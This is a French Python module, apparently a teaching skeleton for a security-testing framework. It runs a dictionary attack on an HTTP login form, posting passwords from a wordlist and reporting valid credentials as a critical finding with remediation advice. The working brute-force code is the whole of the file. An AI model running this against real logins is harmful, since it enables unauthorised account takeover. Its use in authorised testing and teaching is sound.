"""
MODULE À COMPLÉTER — squelette fourni.

Brute force / attaque par dictionnaire contre un formulaire de login HTTP.
SANS hydra : on envoie nous-mêmes les requêtes HTTP POST.

Principe :
  On a une liste de mots de passe (wordlist). Pour chacun, on envoie une
  requête POST au formulaire de login avec un couple (user, password).
  On regarde la réponse pour décider si l'authentification a réussi :
    - redirection (302) vers un espace connecté
    - absence du message d'erreur ("mot de passe incorrect")
    - présence d'un cookie de session
  Dès qu'un couple marche -> Finding CRITICAL.

Ce qui reste à faire par la personne en charge (TODO ci-dessous).
"""

import urllib.request
import urllib.parse
import urllib.error

from core.module_base import AttackModule, Finding, Severity


class BruteForce(AttackModule):
    name = "brute_force"
    description = "Attaque par dictionnaire sur un login HTTP (sans hydra)"

    def _try_login(self, url, username, password, options):
        """
        Envoie UNE tentative de login. Renvoie True si elle semble réussie.

        TODO : adapter selon l'app cible :
          - nom des champs du formulaire (ici 'username'/'password')
          - critère de succès (code 302 ? mot-clé dans la page ?)
        """
        user_field = options.get("user_field", "username")
        pass_field = options.get("pass_field", "password")
        fail_marker = options.get("fail_marker", "incorrect")

        data = urllib.parse.urlencode({
            user_field: username,
            pass_field: password,
        }).encode()

        req = urllib.request.Request(url, data=data, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                body = resp.read().decode(errors="ignore")
                # Succès si le marqueur d'échec est absent de la réponse
                return fail_marker.lower() not in body.lower()
        except urllib.error.HTTPError:
            return False
        except Exception:
            return False

    def run(self, target: str, options: dict) -> list:
        findings = []

        # L'URL du login est construite à partir de la cible.
        # TODO : rendre le chemin configurable (ici on suppose /login).
        login_path = options.get("login_path", "/login")
        port = options.get("port", 5000)
        url = f"http://{target}:{port}{login_path}"

        username = options.get("username", "admin")
        wordlist_path = options.get("wordlist", "wordlists/common_passwords.txt")
        max_attempts = options.get("max_attempts", 200)

        # Lecture de la wordlist
        try:
            with open(wordlist_path, encoding="utf-8", errors="ignore") as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            return [Finding(
                title="Wordlist introuvable",
                severity=Severity.INFO,
                description=f"Fichier {wordlist_path} absent.",
            )]

        tested = 0
        for password in passwords[:max_attempts]:
            tested += 1
            if self._try_login(url, username, password, options):
                findings.append(Finding(
                    title="Identifiants valides trouvés par brute force",
                    severity=Severity.CRITICAL,
                    description=f"Le compte '{username}' accepte un mot de passe faible.",
                    evidence=f"{username} : {password}  (après {tested} essais)",
                    recommendation="Imposer des mots de passe forts + limiter les "
                                   "tentatives (rate limiting / lockout) + MFA.",
                ))
                break  # on s'arrête au premier succès

        if not findings:
            findings.append(Finding(
                title="Brute force sans succès",
                severity=Severity.INFO,
                description=f"{tested} mots de passe testés, aucun n'a fonctionné.",
                recommendation="Résultat attendu si la politique de mot de passe est bonne.",
            ))

        # TODO possibles pour aller plus loin :
        #  - détecter l'absence de rate limiting (si on peut envoyer 200 req
        #    sans être bloqué -> Finding MEDIUM 'pas de protection brute force')
        #  - gérer les cookies/CSRF token si le formulaire en utilise
        return findings
